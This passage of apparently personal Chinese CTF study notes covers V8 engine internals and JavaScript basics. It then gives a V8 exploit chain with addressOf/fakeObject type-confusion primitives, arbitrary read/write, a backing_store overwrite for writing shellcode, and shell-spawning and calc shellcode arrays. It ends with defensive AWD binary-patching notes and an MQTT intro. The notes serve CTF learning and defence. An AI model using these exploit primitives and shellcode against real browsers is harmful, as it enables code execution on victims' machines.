2. 通过向 C1 添加 y 的 offset 信息来创建新的 map：C2

3. 在 C1 中添加转换条件

   Map：C1

   条件：添加 y 时，转换到 C2

4. 此时 C0 和 C1 不再使用，但是它们不会被移除，因为它们可能在将来被重新使用

   ![img](E:\PWN\assets\2018-05-07-130848.png)

对于具有完全相同属性的对象，如果创建类似的对象，自然存在 x 和 y，可以使用创建的 Map。

创建 obj2 的时刻，obj2 的内部指向 C0，但通过与 obj1 相同的方式按 x 和 y 的顺序添加属性，obj2 遵循转换条件完成 C0->C1->C2

![img](E:\PWN\assets\2018-05-07-131159.png)

**注意：如果属性添加顺序不同，即使具有相同名称的属性的对象也将具有不同的转换条件。 因此，最终创建的map也会变成不同的map，并且无法获得加速的好处。**

**另外，如果property添加/删除次数增加太多，Hidden Class的管理会减慢。
因此，此时它不使用Hidden Class，而使用字典类型来管理**





#### property 的管理方法

1. 默认情况下，object 的内部管理时通过 array 实现的

   - In-Object property 

2. 当 property 增加到 11 个以上，使用外部的 array 来管理

   - Fast property

3. 如果在进一步增加 property ，那么就用 object 外的 dictory 来管理

   - slow/dict properties

     - 它也被称为self-contained，因为没有使用map且使用外部的dictory保存所有的信息

     - 尽管实体是一个FixedArray的数组，但它被用作如下所示的字典

       ![img](E:\PWN\assets\2018-05-08-131813.png)



### 垃圾收集器-GC

- GC

  - 一种在 v8 中单独管理 JavaScript 对象（称为 HeapObject）的机制
    - 如何检测废弃的对象并自动释放它们
  - 使用与 Linux heap 不同的区域

- GC区域

  - 除 heap 以外，还有多个由 mmap 存放的区域

  - V8 内部使用的各种 HeapObject 被保留在这个区域

    ![img](E:\PWN\assets\2018-05-11-025437.png)

- heap区域

  - 如果不是 js object（=不应该由 GC 管理），用 C++ 语言管理普通 object
  - **虽然是一个 JavaScript object，但有些例外，存放在 heap 而不是 HeapObject（例如 JsArrayBuffer 的 BackingStore）**



GC有两种 generation （= regins with different management methods）

1. Young Generation
2. Old Generation

根据 GC 中 object 的生存时间，它被分为两类 generation，Young/Old（and New/Old described later)

初次之外，还有一些区域不属于任何一个 generation

为了方便起见，它被写为 Other，但是其实是关于 Large Object Space

![img](E:\PWN\assets\2018-05-11-032534.png)

在源代码中，有些地方包含Old generation的large object space的描述，但基本上认为它们是不同的东西



#### Young Generation

- New Space

  - 新创建的 object 被保留在这里，并且受到 GC 管理
  - Almost all objects
  - code object，map object 和 large object 被排除在外
    - 除了看源码之外还有其他的东西，但是从 exploit 的视角看不重要

- The GC Alogrithm is Cheney's algorithm

  - 为了使用这种算法，它进一步分为两个区域

    - ToSpace

    - FromSpace

      ![img](E:\PWN\assets\2018-05-11-062509.png)

  - 这个 GC 在源码里称为 Scavenge

- Cheney's algorithm

  - Each object is reserved from the beginning of ToSpace

    ![img](E:\PWN\assets\2018-05-11-062616.png)

  - 当 memory exhaustion（空间用罄）时候，GC 被调用

  - 主线程的操作（Javascript执行的线程）被暂停

    ![img](E:\PWN\assets\2018-05-11-062838.png)

  - Switch To Space and From Space

  - Actually dealing with pointer swap（flip）

    ![img](E:\PWN\assets\2018-05-11-070014.png)

  - 仅将 living object 复制到 To Space

    - 首先，确保 live（= alive），copy one starting object

      - 有各种各样的 root objects（such as global objects，built-in object，local objects within the scope of living，etc.)
      - 从Old size 可以访问的 object

      ![img](E:\PWN\assets\2018-05-11-070702.png)

    - 顺次复制 living 的 object

      ![img](E:\PWN\assets\2018-05-11-071307.png)

      - 还有一些要复制到 old generation 的 object 

        **正如后面将会看到的那样，两次在 young generation 的 GC 中幸存下来的对象，被复制到 old generation 的空间而不是复制到 To Space**

    - 完成后，重新选择 root 并重复复制

  - 再次分配之前未分配完成的 obj-e

    - From Space 中还有 garbage 存在，但是因为我们不会再次使用，所以无所谓
    - 之后每次 GC 发生，都会重复上上面的流程

    

#### Old Generation

- old space

  - long-lived objects 存放的区域

    - New Space 中，在两次 GC 之后存活下来的 object

    - old space 发生 GC 的概率比 new space 少（取决于使用过程）

      - 如果一个 object 被移动到 old space，该 object 不会收到 GC 更改 layout 的影响

        ![img](E:\PWN\assets\2018-05-11-191321.png)

  - code space

    - 仅适用于 JIT 的 code object
      - 由于 code object 是 RWX，因此它从一开始就保留在此区域中
        - 由于它是 JIT 代码，因此需要 RWX，所以 memory permissions 与其他地方不同

  - Map space

    - 仅Map object

      - 出于 GC 效率的考虑，Map object 从一开始就位于此区域

        ![img](E:\PWN\assets\2018-05-11-192033.png)

  - old generation 的 GC 算法是 Mark-Sweep-Compact

    - 除New Space 区域以外的所有算法





#### Other

- Large Object Space
  - 保留 600KB 或更大的 object 的区域
    - 它由 mmap 直接分配
    - 如果有多个存放区域，请使用链表进行管理
    - 不在 GC 中移动



### v8的对象模型

#### v8 的 object

- object 
  - v8自己创建的各种各样的类
    - 和 GC 合作
  - 针对 C++ 类结构制作一个触发器
    - 例如，v8 的 object 没有成员变量
    - 它既没有虚函数，也没有构造函数/析构函数



#### Object 和 Tagged Value

##### Object

- Object
  - 由两种类型组成
    - Smi（Small Integer）
      - 整数值
        - 整数由带符号的 31 位范围表示（在32位环境下）
        - 整数由带符号的 32 位范围表示（在64位环境下）
    - HeapObject
      - 除整数值之外的其他类
        - 也适用于不能在 Smi 范围内表达的整数
          - Double value and hold at the end of the pointer（= HeapNumber object）
          - 始终有一个指向 Map 的指针
      - 由于 HeapObject 基本上由 GC 管理，因此它位于 GC 区域（它不存放在堆区域）



##### Smi

如果一个成员的值是一个整数，那么存储它的速度会更快

这就是使用 Smi 的原因

- 对于使用指针来创建一个 整数对象（B）的实现，如图：指针必须被追踪一次，内存访问两次（慢）

  ![img](E:\PWN\assets\2018-05-12-141551.png)

- 对于省略了指向整数对象（B）的指针并且整数直接存放在内部的实现

  指针应该指向的整数值在 V8 中被称为 Smi

  没有必要跟随指针，内存访问执行一次（快速）

  ![img](E:\PWN\assets\2018-05-12-141811.png)







##### Tagged Values

- Tagged Values

  - 同时表示指向 Smi 和 HeapObject 的指针的机制

    但是，不能区分它们是整数值还是指针

    低 1 位（LSB） 是一个标志

- Smi（=Object）

  - 如果 LSB 为 0，则可以通过右移一位获得原始值

    ![img](E:\PWN\assets\2018-05-13-073048.png)

  - 如果 LSB 为 0，则可以通过右移 32 位获得原始值

    ![img](E:\PWN\assets\2018-05-13-073104.png)

- 指向 HeapObject 的指针

  - 32 位

    ![img](E:\PWN\assets\2018-05-13-073143.png)

  - 64 位

    ![img](E:\PWN\assets\2018-05-13-073127.png)

    由于 GC 上的 chunk 在 32 位环境中的 4 字节对齐，64 位环境中是 8 字节对齐，因此 LSB 始终为 0。也就是说，当它存储在内存中时，将其 LSB 设置为1 即代表指针







#### HeapNumber

- 对象值为 double

  - 数字表达式不能在 Smi 范围内表达

  - 继承 Object，HeapObject

    - 内存结构

      ![img](E:\PWN\assets\2018-05-13-074944.png)

      V8 的 HeapObject 完全没有任何成员变量，它完全由偏移量独立表示

- 实际演示

  - Smi 值（0xdeadbee）和 double 值（0xdeadbeef，由于它大于 0x7fffffffff，非SMi）存放在数组中

    ![img](E:\PWN\assets\2018-05-13-080724.png)

  - 由于 0xdeadbee 是 Smi，因此可以通过在内存中搜索，来查找存储在数组中的值

    ![img](E:\PWN\assets\2018-05-13-081323.png)

  - 0xdeadbee 之后的元素应该是 0xdeadbeef（HeapNumber）

    0x41ebd5b7dde00000 是 0xdeadbeef 的 double 值表示

    ![img](E:\PWN\assets\2018-05-13-081433.png)

  - HeapNumber 对象和其他对象连续，

    ![img](E:\PWN\assets\2018-05-13-083012.png)

  



#### PropertyCell（属性单元格）

- Object meaning variable

  - 继承 Object，HeapObject

    - 内存结构：

      ![img](E:\PWN\assets\2018-05-13-084028.png)

- 实际演示

  - 存放 Smi 值（0xdeadbee）

  - 使用 0xdeadbee 搜索此 PropertyCell 在内存中的位置

    ![img](E:\PWN\assets\2018-05-13-084442.png)

    ![img](E:\PWN\assets\2018-05-13-084529.png)

  - 更改为字符串

    - 如果像以前一样检查相同的地址，则 kValueOffset 所保持的值会更改

    - 指向的地址是一个 表示为 “hoge” 的 String 对象

      ![img](E:\PWN\assets\2018-05-13-084737.png)



#### String

- 保存字符串的对象

  - 继承 object，HeapObject，Name

    - 内存结构如下

      ![img](E:\PWN\assets\2018-05-13-085209.png)

- 实际演示

  - 存放在数组中的字符串 “hoge”，“fuga”

  - 用 0xdeadbee 查找这个数组的内存位置

  - 由于 0xdeadbee 是 Smi，可以通过内存搜索找到该值。基于此，确定数组的内存位置

  - 跟在 0xdeadbee（Smi） 之后的元素应该是一个 String 对象，如 “hoge” 或 “fuga”

    ![img](E:\PWN\assets\2018-05-13-124837.png)

  - “hoge”和“fuga”连续存放，没有缺口

    ![img](E:\PWN\assets\2018-05-13-125413.png)





#### Oddball

- 表示特殊值的对象，例如 true，false，undefined

  - 继承 object，HeapObject

- 实际演示

  ![img](E:\PWN\assets\2018-05-13-133139.png)

  ![img](E:\PWN\assets\2018-05-13-133222.png)

![img](E:\PWN\assets\2018-05-13-133358.png)



种类的定义：

![img](E:\PWN\assets\2018-05-13-133447.png)





#### JSObject

- 表示 JavaScript 对象的对象

  - 继承自 Object，HeapObject，JSReceiver

    ![img](E:\PWN\assets\2018-05-13-134206.png)

- properties

  - 称为 NamedProperties，管理通过名称访问的元素。该实体为 FixedArray
  - 当对象具有属性如（a.x）的时候管理

- element

  - 称为 IndexedProperties，管理通过索引访问的元素。该实体为 FixedArray
  - 当对象有索引（如 a[0]）时的管理





#### JSFunction

- 表示 JavaScript funcion 的对象

  - 继承 Object，HeapObject，JSReceiver，JSObject

    内存结构：

    ![img](E:\PWN\assets\2018-05-13-141352.png)

- 实际演示

  - 存放 funcion f() 在数组中

    ![img](E:\PWN\assets\2018-05-13-142310.png)

    ![img](E:\PWN\assets\2018-05-13-142325.png)

  - kCodeEntryOffset 是指向 JIT 代码（RWX区域）的指针







#### JSArray

- Object holding a JavaScript array

  - 继承Object, HeapObject, JSReceiver, JSObject

    - 内存结构：

      ![img](E:\PWN\assets\2018-05-13-143216.png)

- 实际演练



#### JSArrayBuffer



#### Numerical conversion tool







### Javascript  学习

#### let && var

声明或定义一个变量



#### const

定义一个常量





#### 数据类型

##### Number 类型

代表整数和浮点数

还包括所谓的 “特殊数值” ：`Infinity`，`-Infinity`，`NaN`





##### BigInt 类型

因为 number 类型无法安全地表示大于 2 的 53 次方 减 1，所以得用 BigInt 表示任意长度的整数

可以通过将 `n` 附加到整数字段的末尾来创建 `BigInt` 值





##### String 类型

JavaScript 中的字符串必须被括在引号里



##### Boolean 类型

仅包含两个值 `treu` 和 `false`





#####  tyepof 运算符

返回参数的类型

````js
typeof 10n
````





#### 箭头函数

````js
let func = (arg1, arg2, ..., argN) => expression;
````

等同于

````js
let func = function(arg1, arg2, ..., argN) {
  return expression;
};
````



#### 对象的应用和复制

````js
let message = "Hello!";
let phrase = message;
````

`phrase` 实际存储的是 `message` 的地址





````js
let user = {
  name: "John",
  age: 30
};

let clone = {}; // 新的空对象

// 将 user 中所有的属性拷贝到其中
for (let key in user) {
  clone[key] = user[key];
}


//或者
let user = { name: "John" };

let permissions1 = { canView: true };
let permissions2 = { canEdit: true };

// 将 permissions1 和 permissions2 中的所有属性都拷贝到 user 中
Object.assign(user, permissions1, permissions2);
// 现在 user = { name: "John", canView: true, canEdit: true }
````





#### 构造函数

1. 它们的命名以大写字母开业
2. 只能由 `new` 操作符来执行



#### 数组方法

##### 遍历：forEach

##### 在数组中搜索

`aar.indexOf(item,form)` ：从索引 form 开始搜索 item，如果找到了就返回索引

`aar.includes(item,form)` ：从索引 form 开始搜索 item，如果找到了就返回 true

##### Array.from

接受一个可迭代或类数组的值，并从中获取一个真正的数组







#### ArrayBuffer

`ArrayBuffer` —— 对固定长度的连续内存空间的引用

创建方式：

````js
let buffer = new ArrayBuffer(16); // 创建一个长度为 16 的 buffer
alert(buffer.byteLength); // 16
````

它会分配一个 16 字节的连续内存空间，并用 0 进行预填充。

>`ArrayBuffer` 和 `Array` 没有任何共同之处：
>
>- 长度是固定的，无法增加或减少它的长度
>- 正好占用内存中的那么多空暗金
>- 要访问单个字节，需要另一个 `视图` 对象，而不是 `buffer[index]`



如果要操作 `ArrayBuffer`，需要使用视图对象

视图对象本身不存储任何东西，透过它来解释存储在 `ArrayBuffer` 中的字节

例如：

- `Uint8Array` —— 将 `ArrayBuffer` 中的每个字节视为 0 到 255 之间的单个数字。这称为 8 位无符号整数
- `Uint16Array` —— 将每 2 个字节视为 0 到 65535 之间的单个数字。这称为 16 位无符号整数
- `Uint32Array` —— 将每 4 个字节视为 0 到 4294967295 之间的单个数字。这称为 32 位无符号整数
- `Float64Array` —— 将每 8 个字节视为一个 5.0x10<sup>-324</sup> 到 1.8x10<sup>308</sup> 之间的浮点数。



#### DataView

`DataView` 是在 `ArrayBuffer` 上的一种特殊的超灵活的未类型化视图。它允许以任何格式访问任何偏移量（offset）的数据

- 对于类型化的数组，构造器决定了其格式。整个数组应该是统一的。第 i 个数字是 `arr[i]`
- 通过 `DataView` ，我们可以使用 `.getUint8(i)` 或 `.getUint16(i)` 之类的方法访问数据，我们在调用方法时选择格式，而不是在构造的时候



语法：

````js
new DataView(buffer, [byteOffset], [byteLength])
````

- `buffer` —— 底层的 `ArrayBuffer` 。于类型化数组不同，`DataView` 不会自行创建缓冲区（buffer）。需要实现准备好
- `byteOffset` —— 视图的起始字节位置（默认为0）
- `byteLength` —— 视图的字节长度（默认至 `buffer` 的末尾）



方法：

- `setBigUint64()` 方法在距 DataView 的起始位置的指定字节偏移处存储一个无符号的64为整数值

  - 语法：

    ````js
    dataview.setBigUint64(byteOffset, value [, littleEndian])
    ````

    `byteoffset`：字节偏移量

    `value`: 作为一个 BigInt 类型设置的数值

    `littleEndian`：为可选参数，表示这个 64 位整数是否以 little-endian 或者 big-endian 格式存储。如果设置为 false 或者未指定（undefined），将会写入一个 big-endian 格式的数值。











## 通用利用链研究

[【V8】通用利用链研究 | Loora1N's Blog | 鹭雨](https://loora1n.github.io/2024/07/25/【V8】通用利用链研究/)

### 数据存储结构

```javascript
a = [2.1];
b = {"a": 1};
c = [b];
%DebugPrint(a);
%DebugPrint(b);
%DebugPrint(c);
%SystemBreak();
```

对照变量a的job结果和内存内容如图，我们可以推断出a的数据存储结构

![image-20240724150943906](E:\PWN\assets\image-20240724150943906.png)

```
 32 bit map addr | 32 bit properties addr | 32 bit elements addr | 32 bit length|
```

可以注意到只存储了低32位的地址，这是因为在当前版本的v8中，对地址进行了压缩，因为高32bit地址的值是一样的。



同理分析`elements`的结构，可以得到大致

![image-20240724151241342](E:\PWN\assets\image-20240724151241342.png)

````
 32 bit map addr | 32 bit length | value ......
````



注意到 map 结构体中存在一项成员用以标注 elements 类型：

```
- elements kind: PACKED_ELEMENTS
```

因此可以直接将一个变量的 map 地址赋给另外一个变量，使得在读取值时错误解析数据类型，也就是所谓的“类型混淆”。类型混淆是有可能造成地址泄露的，可以考虑这样的代码：

````
float_arr= [2.1];
obj_arr=[float_arr];
%DebugPrint(a);
%DebugPrint(b);
%SystemBreak();
````

正常访问 `obj_arr[0]` 会得到一个对象，但如果修改 `obj_arr` 的 `map` 为 `float_arr` 的 `map`，就会认为 `obj_arr` 是一个浮点数数组，那么此时访问 `obj_arr[0]` 就会得到 `float_arr` 的地址





### 数据读取

#### addressOf

同上所述，将这种类型混淆的读取方式称之为 `addressOf` ，一般写法如下

````js
//获取某个变量的地址
var other={"a":1};
var obj_array=[other];
var double_array=[2.1];
var double_array_map=double_array.getMap();//假设我们有办法获取到其 map 值
function addressOf(target_var)
{
	obj_array[0]=target_var;
	obj_array.setMap(double_array_map);//设置其 map 为浮点数数组的 map
	let target_var_addr=float_to_int(obj_array[0]);//读取obj_array[0]并将该浮点数转换为整型
	return target_var_addr;//此处返回的是 target_var 的对象结构体地址
}
````





#### fakeObject

与 `addressOf` 的步骤相反，将 `float_arr` 的 `map` 改为 `obj_arr 的 map`，使得在访问 `float_arr[0]` 时得到一个以 `float_arr[0]` 地址为起始的对象

````js
//将某个地址转换为对象
var other={"a":1};
var obj_array=[other];
var double_array=[2.1];
var obj_array_map=obj_array.getMap();//假设我们有办法获取到其 map 值
function fakeObject(target_addr)
{
	double_array[0]=int_to_float(target_addr+1n);//将地址加一以区分对象和数值
	double_array.setMap(obj_array_map);
	let fake_obj=double_array[0];
	return fake_obj;
}
````



#### 任意地址读

可以尝试构造出这样一个结构：

````js
var fake_array=[double_array_map,int_to_float(0x4141414141414141n)];
````

其在内存中的布局应为：

````js
| 32bit elements map | 32bit length | 64bit double_array_map | 64bit 0x4141414141414141 |element
| 32bit fake_array map | 32bit properties | 32bit elements | 32bit length |JSArray
````

接下来通过 addressOf 获取 fake_array 的地址，然后就能够计算出 double_array_map 的地址；再通过 fakeObject 将这个地址伪造成一个对象数组，对比下面的内存布局：

````js
| 32bit map addr | 32bit properties addr | 32bit elements addr | 32bit length |JSArray
````

此处的 fake_array[0] 成为了 JSArray 的 map 和 properties ，fake_array[1] 被当作了 elements addr 和 length，通过修改 fake_array[1] 就能够使该 elements 指向任意地址，再访问 fakeObject[0] 即可读取该地址处的数据了(此处 double_array_map 需要对应为一个 double 数组的 map)

````js
var fake_array=[double_array_map,int_to_float(0x4141414141414141n)];

function read64_addr(addr)
{
	var fake_array_addr=addressOf(fake_array);
	var fake_object_addr=fake_array_addr-0x10n;
	var fake_object=fakeObject(fake_object_addr);
	fake_array[1]=int_to_float(addr-8n+1n);
	return fake_object[0];
	
} 
````





### 任意地址写

同上一小节一样，只需要将最后的 return 修改为写入即可：

````js
var fake_array=[double_array_map,int_to_float(0x4141414141414141n)];

function write64_addr(addr,data)
{
	var fake_array_addr=addressOf(fake_array);
	var fake_object_addr=fake_array_addr-0x10n;
	var fake_object=fakeObject(fake_object_addr);
	fake_array[1]=int_to_float(addr-8n+1n);
	fake_object[0]=data;
} 
````







### shellcode写入

> 设置的 elements 地址为 addr-8n+1n，我们想要写 shellcode 的地址一般都是内存段在开头，那么更前面的内存空间则是未开辟的，写入时会因为访问未开辟的内存空间发生异常。因此直接性的写入不太能够成功，但间接性的方法或许还是存在的，如果向某个对象中写入数据不需要经过 map 和 length，或许就能够顺利完成了。

见如下代码

```
var data_buf = new ArrayBuffer(0x10);
var data_view = new DataView(data_buf);
data_view.setFloat64(0, 2.0, true);
%DebugPrint(data_buf);
%DebugPrint(data_view);
%SystemBreak();
```

输出

```
DebugPrint: 0x16eb080499b9: [JSArrayBuffer]
 - map: 0x16eb08203271 <Map(HOLEY_ELEMENTS)> [FastProperties]
 - prototype: 0x16eb081ca361 <Object map = 0x16eb08203299>
 - elements: 0x16eb0800222d <FixedArray[0]> [HOLEY_ELEMENTS]
 - embedder fields: 2
 - backing_store: 0x559afc82d780
 - byte_length: 16
 - max_byte_length: 16
 - detachable
 - properties: 0x16eb0800222d <FixedArray[0]>
 - All own properties (excluding elements): {}
 - embedder fields = {
    0, aligned pointer: (nil)
    0, aligned pointer: (nil)
 }
0x16eb08203271: [Map]
 - type: JS_ARRAY_BUFFER_TYPE
 - instance size: 64
 - inobject properties: 0
 - elements kind: HOLEY_ELEMENTS
 - unused property fields: 0
 - enum length: invalid
 - stable_map
 - back pointer: 0x16eb080023b5 <undefined>
 - prototype_validity cell: 0x16eb08142405 <Cell value= 1>
 - instance descriptors (own) #0: 0x16eb080021c1 <Other heap object (STRONG_DESCRIPTOR_ARRAY_TYPE)>
 - prototype: 0x16eb081ca361 <Object map = 0x16eb08203299>
 - constructor: 0x16eb081ca28d <JSFunction ArrayBuffer (sfi = 0x16eb08149bed)>
 - dependent code: 0x16eb080021b9 <Other heap object (WEAK_FIXED_ARRAY_TYPE)>
 - construction counter: 0

DebugPrint: 0x16eb080499f9: [JSDataView]
 - map: 0x16eb08202ca9 <Map(HOLEY_ELEMENTS)> [FastProperties]
 - prototype: 0x16eb081c8665 <Object map = 0x16eb08202cd1>
 - elements: 0x16eb0800222d <FixedArray[0]> [HOLEY_ELEMENTS]
 - embedder fields: 2
 - buffer =0x16eb080499b9 <ArrayBuffer map = 0x16eb08203271>
 - byte_offset: 0
 - byte_length: 16
 - properties: 0x16eb0800222d <FixedArray[0]>
 - All own properties (excluding elements): {}
 - embedder fields = {
    0, aligned pointer: (nil)
    0, aligned pointer: (nil)
 }
0x16eb08202ca9: [Map]
 - type: JS_DATA_VIEW_TYPE
 - instance size: 56
 - inobject properties: 0
 - elements kind: HOLEY_ELEMENTS
 - unused property fields: 0
 - enum length: invalid
 - stable_map
 - back pointer: 0x16eb080023b5 <undefined>
 - prototype_validity cell: 0x16eb08142405 <Cell value= 1>
 - instance descriptors (own) #0: 0x16eb080021c1 <Other heap object (STRONG_DESCRIPTOR_ARRAY_TYPE)>
 - prototype: 0x16eb081c8665 <Object map = 0x16eb08202cd1>
 - constructor: 0x16eb081c8461 <JSFunction DataView (sfi = 0x16eb081482c9)>
 - dependent code: 0x16eb080021b9 <Other heap object (WEAK_FIXED_ARRAY_TYPE)>
 - construction counter: 0
```

可以注意到`JSDataView`的`buffer`指向了`JSArrayBuffer`，而`JSArrayBuffer`的 `backing_store`则指向了实际的数据储存地址，那么如果我们能够写`backing_store`为 `shellcode`内存段，就可以通过`JSDataView`的`setFloat64`方法直接写入了





### shellcode

````js
//Linux x64
var shellcode = [  
  0x2fbb485299583b6an,  
  0x5368732f6e69622fn,  
  0x050f5e5457525f54n  
];  

//Windows 计算器
var shellcode = [  
	0xc0e8f0e48348fcn,  
	0x5152504151410000n,  
	0x528b4865d2314856n,  
	0x528b4818528b4860n,  
	0xb70f4850728b4820n,  
	0xc03148c9314d4a4an,  
	0x41202c027c613cacn,  
	0xede2c101410dc9c1n,  
	0x8b20528b48514152n,  
	0x88808bd001483c42n,  
	0x6774c08548000000n,  
	0x4418488b50d00148n,  
	0x56e3d0014920408bn,  
	0x4888348b41c9ff48n,  
	0xc03148c9314dd601n,  
	0xc101410dc9c141acn,  
	0x244c034cf175e038n,  
	0x4458d875d1394508n,  
	0x4166d0014924408bn,  
	0x491c408b44480c8bn,  
	0x14888048b41d001n,  
	0x5a595e58415841d0n,  
	0x83485a4159415841n,  
	0x4158e0ff524120ecn,  
	0xff57e9128b485a59n,  
	0x1ba485dffffn,  
	0x8d8d480000000000n,  
	0x8b31ba4100000101n,  
	0xa2b5f0bbd5ff876fn,  
	0xff9dbd95a6ba4156n,  
	0x7c063c28c48348d5n,  
	0x47bb0575e0fb800an,  
	0x894159006a6f7213n,  
	0x2e636c6163d5ffdan,  
	0x657865n,  
];
````





### 其他函数

````js
function float_to_int(f)  
{  
  	f64[0] = f;  
    return bigUint64[0];  
}  
  
function int_to_float(i)  
{  
    bigUint64[0] = i;  
    return f64[0];  
}  
````







## trick

当需要写入常量时，比如要将 shellcode 写入常量值时，需要写入浮点数，因为只有浮点数才不会出现精度丢失。只有用 double 才能把完整的64位信息写入。



示例：

````js
return [1.97118242283721e-246, ...]
````

- 把这个 double 作为 **常量池** 的一部分，完整地写进 RWX 页面（8 字节原样不动）
- 不会对它做任何精度截断、Smi 标记、Map 检查
- 直接按 IEEE 754 格式原封不动地存 8 字节





至于为什么不用 BigInt 是因为：

- 每个 BigInt 都会创建一个 独立的 HeapBigInt 对象
- 这些对象分配在 普通堆 上（不是常量池！）
- 而且是 可变对象（MutableHeapNumber）
- 更要命的是：它们随时可能被 GC 移动！











# AWDP

## 1.patch 整数溢出

跳转指令

无符号跳转

| 汇编指令 | 描述                           |
| -------- | ------------------------------ |
| JA       | 无符号大于则跳转               |
| JNA      | 无符号不大于则跳转             |
| JAE      | 无符号大于等于则跳转（同JNB）  |
| JNAE     | 无符号不大于等于则跳转（同JB） |
| JB       | 无符号小于则跳转               |
| JNB      | 无符号不小于则跳转             |
| JBE      | 无符号小于等于则跳转（同JNA）  |
| JBNE     | 无符号不小于等于则跳转（同JA） |

有符号跳转

| 汇编指令 | 描述                           |
| -------- | ------------------------------ |
| JG       | 有符号大于则跳转               |
| JNG      | 有符号不大于则跳转             |
| JGE      | 有符号大于等于则跳转（同JNL）  |
| JNGE     | 有符号不大于等于则跳转（同JL） |
| JL       | 有符号小于则跳转               |
| JNL      | 有符号不小于则跳转             |
| JLE      | 有符号小于等于则跳转（同JNG）  |
| JNLE     | 有符号不小于等于则跳转（同JG） |

一般都是题目在判断时使用int，在执行时使用unsigned int，所以判断时修改为无符号跳转即可



## 2.patch栈溢出

修改对应寄存器长度即可



## 3.patch 格式化字符串

①可以修改printf为puts，但是会导致多输出\n，可能会导致check不过

②添加个"%s"的参数，可以考虑利用空闲的地址去添加指令，然后跳转过去（此方法并未实践）



## 4.沙箱

E:\CTFtools\pwn沙盒\evilPatcher-main

自动识别32位和64位

```shell
python evilPatcher.py elfFile ./sandboxs/mini_sandbox.asm
```



## 5.小工具

- 工具

  - `IDA`
  - 加沙箱：https://github.com/TTY-flag/evilPatcher#/
  - https://github.com/aftern00n/AwdPwnPatcher#/

- 使用

  - 加沙箱通防

    - `sandboxs`里改禁用规则
    - `python3 evil_patcher.py file_name sandboxfile`

  - `IDA`的`patch`步骤：`Edit -> Patch program -> Apply patches to input file`

  - `AWDPwnPatcher`使用

    - `from AwdPwnPatcher import *binary = "filename"awd_pwn_patcher = AwdPwnPatcher(binary)`
    - `add_patch_in_ehframe(assembly="", machine_code=[])`
    - `patch_origin(start, end=0, assembly="", machine_code=[], string="")`
    - `patch_by_jmp(self, jmp_from, jmp_to=0, assembly="", machine_code=[])`
    - `patch_by_call(self, call_from, assembly="", machine_code=[])`
    - `add_constant_in_ehframe(self, string)`
    - `save(self, save_path="")`

  - 格式化字符串漏洞

    - `32`位

      ```python
      from AwdPwnPatcher import *
      binary = "filename"
      awd_pwn_patcher = AwdPwnPatcher(binary)
      
      awd_pwn_patcher.patch_fmt_by_call(address)  #call printf地址
      awd_pwn_patcher.save()
      ```

      

    - `64`位

      ```python
      from AwdPwnPatcher import *
      binary = "filename"
      awd_pwn_patcher = AwdPwnPatcher(binary)
      
      fmt_offset = awd_pwn_patcher.add_constant_in_ehframe("%s\\x00\\x00")  #添加%s
      
      assembly = """
      mov rsi, qword ptr [rbp-0x8]
      lea rdi, qword ptr [{}]
      """.format(hex(fmt_offset))
      
      awd_pwn_patcher.patch_by_jmp(0x706, jmp_to=0x712, assembly=assembly)    #改printf，mov rax地址和call printf地址
      awd_pwn_patcher.save()
      ```

  - 栈溢出

    

    ```python
    from AwdPwnPatcher import *
    binary = "filename"
    awd_pwn_patcher = AwdPwnPatcher(binary)
    
    assembly = '''
    push 0x20   #缩小输入范围，控制寄存器push进去的值
    '''
    
    awd_pwn_patcher.patch_origin(0x8048476, end=0x804847b, assembly=assembly)   #原push地址和push的下一条地址
    awd_pwn_patcher.save()
    ```

  - `UAF`

    - `32`位

      ```python
      from AwdPwnPatcher import *
      binary = "./filename"
      awd_pwn_patcher = AwdPwnPatcher(binary)
      
      assembly = """
      add esp, 0x10
      mov eax, 0
      mov edx, dword ptr [ebp - 0x20]
      mov eax, 0x804a060  #被释放的地址
      lea eax, dword ptr [eax + edx*4]
      mov dword ptr [eax], 0
      """
      
      awd_pwn_patcher.patch_by_jmp(0x80485bf, jmp_to=0x80485c7, assembly=assembly)    #call free地址和下一条地址
      awd_pwn_patcher.save()
      ```

    - `64`位

      

      

      python

      ```python
      from AwdPwnPatcher import *
      binary = "./filename"
      awd_pwn_patcher = AwdPwnPatcher(binary)
      
      assembly = """
      mov eax, 0
      mov eax, dword ptr [rbp - 0x1c]
      cdqe
      lea rdx, qword ptr [0x201040]
      lea rax, qword ptr [rdx + rax*8]
      mov qword ptr [rax], 0
      """
      
      awd_pwn_patcher.patch_by_jmp(0x838, jmp_to=0x83d, assembly=assembly)
      awd_pwn_patcher.save()
      ```

  - `gets` 栈溢出

    只有`gets`函数能够接受用户输入时，将流程劫持到`.eh_frame`段，利用`syscall`构造`read`函数，就能控制输入数据的长度。

    

    

    assembly

    ```assembly
    .eh_frame:0000000000400F7D mov     rax, 0          ;#define __NR_read 0
    .eh_frame:0000000000400F84 mov     rdi, 0          ; fd
    .eh_frame:0000000000400F8B lea     rsi, [rbp+buf]  ; buf
    .eh_frame:0000000000400F8E mov     rdx, 90h        ; count
    .eh_frame:0000000000400F95 syscall
    .eh_frame:0000000000400F97 jmp     loc_400AB4
    ```

  - 负数绕过：输入负数`-1`也满足`jle`，修复方法：将`JLE`改为`JBE`

    

    

    assembly

    ```assembly
    cmp     eax, 20h
    jle     short loc_8048777
    ```

# other

## mqtt

### 交互

#### MQTT协议概述

MQTT协议采用发布/订阅模式，客户端通过订阅特定的主题来接收消息，而发布者则向这些主题发送消息。MQTT服务器（又称为代理）负责将消息从发布者路由到订阅者。这种模式使得系统扩展性和维护性得到了极大的提升。

MQTT的工作原理包括以下几个关键部分：

- **会话（Session）**：每个客户端与MQTT服务器建立一个会话，用于存储客户端状态和订阅信息。
- **主题（Topic）**：客户端通过主题进行消息的发布和订阅，主题采用层次结构的命名方式。
- **消息传递机制**：包括QoS（Quality of Service）三个等级，确保消息在传输过程中的可靠性和顺序性。

#### paho-mqtt库介绍

paho-mqtt是一个Python客户端库，它实现了MQTT协议的客户端功能，由Eclipse Paho项目提供。paho-mqtt库提供了一套简单易用的API，使得开发者在Python环境中能够轻松实现MQTT客户端的创建、消息的发布与订阅等功能。

选择paho-mqtt库的原因有以下几点：

- **广泛支持**：作为Eclipse Paho项目的一部分，paho-mqtt在多个编程语言和平台都有良好的支持。
- **易用性**：paho-mqtt的API设计简单直观，易于理解和上手。
- **社区活跃**：paho-mqtt拥有一个活跃的社区，提供了丰富的文档和示例。

#### 安装paho-mqtt库

安装paho-mqtt库非常简单，可以通过Python的包管理工具pip进行安装：

```shell
pip install paho-mqtt
```

